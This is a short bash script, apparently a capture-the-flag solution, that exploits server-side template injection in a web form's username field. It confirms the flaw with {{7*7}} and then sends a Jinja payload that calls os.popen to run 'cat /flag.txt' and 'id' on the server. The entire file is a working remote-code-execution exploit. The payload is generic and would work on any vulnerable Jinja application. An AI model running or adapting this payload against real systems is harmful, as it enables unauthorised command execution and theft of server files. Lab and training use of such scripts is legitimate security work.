#!/bin/bash
set -e

TARGET="${1:-http://localhost:80}"

extract_result() {
    python3 -c "
import sys, re
html = sys.stdin.read()
m = re.search(r'<div id=\"result\">(.*?)</div>', html, re.DOTALL)
if m:
    text = re.sub(r'<[^>]+>', '', m.group(1)).strip()
    print(text)
"
}

PROBE=$(curl -s -X POST "$TARGET/submit" -d "username={{7*7}}&score=0")
echo "$PROBE" | grep -q "49" || { echo "[-] Not vulnerable"; exit 1; }
echo "[+] SSTI confirmed"

FLAG_RESULT=$(curl -s -X POST "$TARGET/submit" \
    --data-urlencode "username={{config.__class__.__init__.__globals__['os'].popen('cat /flag.txt').read()}}" \
    --data-urlencode "score=0")
echo "[+] Flag: $(echo "$FLAG_RESULT" | extract_result)"

ID_RESULT=$(curl -s -X POST "$TARGET/submit" \
    --data-urlencode "username={{config.__class__.__init__.__globals__['os'].popen('id').read()}}" \
    --data-urlencode "score=0")
echo "[+] id:   $(echo "$ID_RESULT" | extract_result)"
